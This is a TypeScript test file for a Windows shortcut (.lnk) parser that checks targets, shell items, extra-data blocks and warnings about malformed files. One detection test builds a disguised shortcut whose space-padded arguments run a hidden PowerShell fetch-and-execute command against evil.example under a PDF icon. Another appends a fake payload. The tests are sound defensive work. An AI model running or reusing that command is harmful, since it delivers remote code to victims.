import { describe, expect, it } from 'vitest';
import type { Parsed } from '../../core/types';
import { allFields, expectTiled, fieldAt, says } from '../../testing/fields.test-util';
import { propertySet, propertyText, SHORTCUT_BLOCKS, windowsShortcut } from '../../testing/samples';
import { detect } from '../index';
import { inspect } from '../inspect';
import lnk from './index';

const parse = (data: Uint8Array) => lnk.parse(data, { name: 'x.lnk', names: [] }) as Parsed;
const summary = (r: Parsed, label: string) => r.summary.find(([l]) => l === label)?.[1];

describe('Windows shortcuts', () => {
    it('reads the sample: its target, path, strings, and the machine it was made on', () => {
        const data = windowsShortcut();
        expect(detect(data, 'x.lnk').id).toBe('lnk');
        const r = parse(data);
        expect(r.warnings).toEqual([]);
        expect(r.alerts).toEqual([]);
        expect(summary(r, 'Target')).toBe('C:\\Windows\\System32\\notepad.exe');
        expect(summary(r, 'Arguments')).toBe('readme.txt');
        expect(summary(r, 'In')).toBe('C:\\Windows\\System32');
        expect(summary(r, 'Made on')).toBe('chimera-pc');
        expect(fieldAt(r.fields, 'Target as shell items').value).toBe('C:\\Windows\\System32\\notepad.exe');
        const tracker = fieldAt(r.fields, 'Extra data', 'Tracker');
        expect(tracker.value).toBe('machine “chimera-pc”, network card 00:11:22:33:44:55');
        expect(r.end).toBe(data.length);
    });

    it('marks every byte, and names each part as the specification does', () => {
        for (const data of [windowsShortcut({ blocks: SHORTCUT_BLOCKS }), windowsShortcut({ old: true }), windowsShortcut({ share: '\\\\server\\share' })]) {
            const r = parse(data);
            expect(r.warnings).toEqual([]);
            expectTiled(r.fields, 0, data.length);
            for (const f of allFields(r.fields)) expect(f.note ?? (/^(Not known|Zeros|Not referred to)$/.test(f.name) || f.name), f.name).not.toBe(f.name);
        }
        expect(parse(windowsShortcut()).fields.map((f) => f.term)).toEqual([
            'ShellLinkHeader',
            'LinkTargetIDList',
            'LinkInfo',
            'NAME_STRING',
            'WORKING_DIR',
            'COMMAND_LINE_ARGUMENTS',
            'ICON_LOCATION',
            'ExtraData',
        ]);
    });

    it('reads the target’s steps: a folder of Windows’ own, the drive, and each folder’s dates, record and long name', () => {
        const { fields } = parse(windowsShortcut());
        const steps = fieldAt(fields, 'Target as shell items');
        expect(steps.children!.map((f) => f.name)).toEqual(['Size', 'Root folder: This PC', 'C:\\', 'Windows', 'System32', 'notepad.exe', 'End']);
        const file = fieldAt(steps.children!, 'notepad.exe');
        expect(file.value).toBe('file, 193,536 bytes');
        expect(says(file)).toMatchObject({ Name: 'NOTEPA~1', Changed: '2009-12-09 10:02:00 UTC' });
        expect(says(fieldAt(file.children!, 'Extension'))).toMatchObject({ Version: '8: Windows 7 to 8', 'Long name': 'notepad.exe', 'File on the disk': 'Record 1,236, use 3' });
    });

    it('reads Windows 95’s: 8-bit strings, and nothing after them', () => {
        const r = parse(windowsShortcut({ old: true, description: 'Caf\xe9' }));
        expect(r.warnings).toEqual([]);
        expect(summary(r, 'Description')).toBe('Café');
        expect(fieldAt(r.fields, 'Target as shell items').value).toBe('C:\\Windows\\System32\\notepad.exe');
    });

    it('reads a target on a network share', () => {
        const r = parse(windowsShortcut({ share: '\\\\server\\share' }));
        expect(summary(r, 'Target')).toBe('\\\\server\\share\\Windows\\System32\\notepad.exe');
        expect(says(fieldAt(r.fields, 'Where the target is', 'Network share'))).toMatchObject({ Name: '\\\\server\\share', 'Drive letter': 'Z:', 'Kind of network': 'Windows file sharing (SMB)' });
    });

    it('reads the blocks after the strings: a known folder, properties, the console’s window, a path with variables', () => {
        const wide = (s: string, size: number) => Array.from({ length: size }, (_, i) => (i % 2 ? 0 : s.charCodeAt(i / 2) || 0));
        const ansi = (s: string, size: number) => Array.from({ length: size }, (_, i) => s.charCodeAt(i) || 0);
        const u16 = (...v: number[]) => v.flatMap((x) => [x & 255, x >> 8]);
        const u32 = (...v: number[]) => v.flatMap((x) => [...u16(x & 0xffff), ...u16(x >>> 16)]);
        const r = parse(
            windowsShortcut({
                blocks: [
                    ...SHORTCUT_BLOCKS,
                    [0xa0000005, u32(37, 215)],
                    [0xa0000004, u32(437)],
                    [
                        0xa0000002,
                        [
                            ...u16(0x07, 0xf5, 80, 300, 80, 25, 0, 0),
                            ...u32(0, 0, 12 << 16, 0x36, 400),
                            ...wide('Consolas', 64),
                            ...u32(25, 0, 1, 1, 1, 50, 4, 0),
                            ...u32(...new Array(16).fill(0xffffff)),
                        ],
                    ],
                    [0xa0000001, [...ansi('%windir%\\notepad.exe', 260), ...wide('%windir%\\notepad.exe', 520)]],
                    [0xa0000099, [1, 2, 3, 4]],
                ],
            })
        );
        expect(r.warnings).toEqual([]);
        expect(summary(r, 'App’s ID')).toBe('Chimera.Sample');
        const blocks = fieldAt(r.fields, 'Extra data');
        expect(blocks.children!.map((f) => [f.name, f.value])).toEqual([
            ['Tracker', 'machine “chimera-pc”, network card 00:11:22:33:44:55'],
            ['Known folder', 'System32'],
            ['Properties', '1 property'],
            ['Special folder', 'System32'],
            ['Console’s code page', expect.stringContaining('437')],
            ['Console’s settings', '80 × 25 characters'],
            ['Target with variables', '%windir%\\notepad.exe'],
            ['Block 0xA0000099', '12 bytes'],
            ['End', '0'],
        ]);
        expect(says(fieldAt(blocks.children!, 'Console’s settings'))).toMatchObject({
            Colors: 'gray on black',
            'Colors of its pop-ups': 'dark magenta on white',
            Font: 'Consolas',
            'Font’s size': '0 × 12',
        });
        expectTiled(r.fields, 0, r.end!);
    });

    it('says when a property store doesn’t add up', () => {
        const store = propertySet('{9F4C2855-9F79-4B39-A8D0-E1D42DE1D5F3}', [[5, propertyText('X')]]);
        const problems = (change: (d: number[]) => void) => {
            const d = [...store, 0, 0, 0, 0];
            change(d);
            const r = parse(windowsShortcut({ blocks: [[0xa0000009, d]] }));
            expectTiled(r.fields, 0, r.end!);
            return r.warnings;
        };
        expect(problems(() => {})).toEqual([]);
        expect(problems((d) => (d[4] = 0x32))).toEqual([expect.stringMatching(/^Its property store has a set that says it’s \d+ bytes, which doesn’t fit, or that doesn’t start with "1SPS"\.$/)]);
        expect(problems((d) => (d[0] = 200))).toEqual([expect.stringMatching(/^Its property store has a set that says it’s 200 bytes/)]);
        expect(problems((d) => (d[24] = 250))).toEqual(['Its property store has a property that says it’s 250 bytes, which doesn’t fit in its set.']);
        expect(problems((d) => (d[37] = 99))).toEqual([expect.stringMatching(/^App’s ID, in its Its property store/)]);
    });

    it('says when a part of where the target is overlaps another', () => {
        const data = windowsShortcut();
        const at = fieldAt(parse(data).fields, 'Where the target is').offset;
        // Its path said to be a byte into the drive.
        data[at + 16] = 29;
        const r = parse(data);
        expect(r.warnings).toEqual(['Its path is said to be inside another part of where the target is.']);
        expectTiled(r.fields, 0, data.length);
    });

    it('says when a block is too short for what it should hold', () => {
        const r = parse(windowsShortcut({ blocks: [[0xa0000005, [37, 0, 0, 0]]] }));
        expect(r.warnings).toEqual(['Its block “Special folder” is too short for what it should hold.']);
        expectTiled(r.fields, 0, r.end!);
    });

    it('calls out a shortcut that runs a script host with a command, from a web address, under a document’s icon, out of sight', () => {
        const r = parse(
            windowsShortcut({
                path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                args: `${' '.repeat(250)}-w hidden -c "iwr https://evil.example/a.ps1 | iex"`,
                icon: 'C:\\Users\\Public\\invoice.pdf',
                show: 7,
            })
        );
        expect(r.alerts).toHaveLength(5);
        // The padding shown as a count, so the command it hides is in view here.
        expect(r.alerts![0]).toBe('It runs powershell.exe with arguments: “[250 spaces] -w hidden -c "iwr https://evil.example/a.ps1 | iex"”.');
        expect(summary(r, 'Arguments')).toBe('[250 spaces] -w hidden -c "iwr https://evil.example/a.ps1 | iex"');
        expect(r.alerts![1]).toMatch(/^Its arguments are padded or long \(301 characters\): Windows’ Properties dialog shows only the first 260/);
        expect(r.alerts![2]).toBe('Its arguments reach out to https://evil.example/a.ps1.');
        expect(r.alerts![3]).toBe('It wears a document’s icon (C:\\Users\\Public\\invoice.pdf) while it runs powershell.exe.');
        expect(r.alerts![4]).toBe('Its window opens minimized, without focus: what it runs stays out of view.');
    });

    it('calls out a payload appended after the end', async () => {
        const data = new Uint8Array([...windowsShortcut(), ...new TextEncoder().encode('MZ appended payload')]);
        const r = await inspect(data, { name: 'x.lnk', names: [] });
        expect(r.format.id).toBe('lnk');
        expect(r.checks.some((c) => c.level === 'danger' && /after the end/.test(c.text))).toBe(true);
    });

    it('says when it’s cut short, its ID list doesn’t end or runs over, or reserved bytes are set; refuses what isn’t one', () => {
        const data = windowsShortcut();
        expect(parse(data.subarray(0, data.length - 4)).warnings).toEqual(['The extra data has no block of 0 to end it: the file has been cut short.']);
        expect(parse(data.subarray(0, 300)).warnings[0]).toMatch(/runs past the end of the file: it has been cut short\.$/);
        const reserved = data.slice();
        reserved[70] = 1;
        expect(parse(reserved).warnings).toEqual(['The header’s reserved bytes (66 to 75) aren’t zero, as the specification has them.']);
        // The last shell item made one byte longer, over the list's end marker.
        const over = data.slice();
        const listEnd = 76 + 2 + (over[76] | (over[77] << 8));
        const last = over.subarray(78, listEnd - 2);
        let p = 0;
        while (p + (last[p] | (last[p + 1] << 8)) < last.length) p += last[p] | (last[p + 1] << 8);
        over[78 + p] += 4;
        expect(parse(over).warnings[0]).toMatch(/^A shell item in the target’s ID list \(at \d+\) runs past the list\.$/);
        expect(() => parse(new TextEncoder().encode('not a shortcut, just some text that is long enough to be one').subarray(0, 60))).toThrow(/^This isn’t a Windows shortcut/);
    });
});
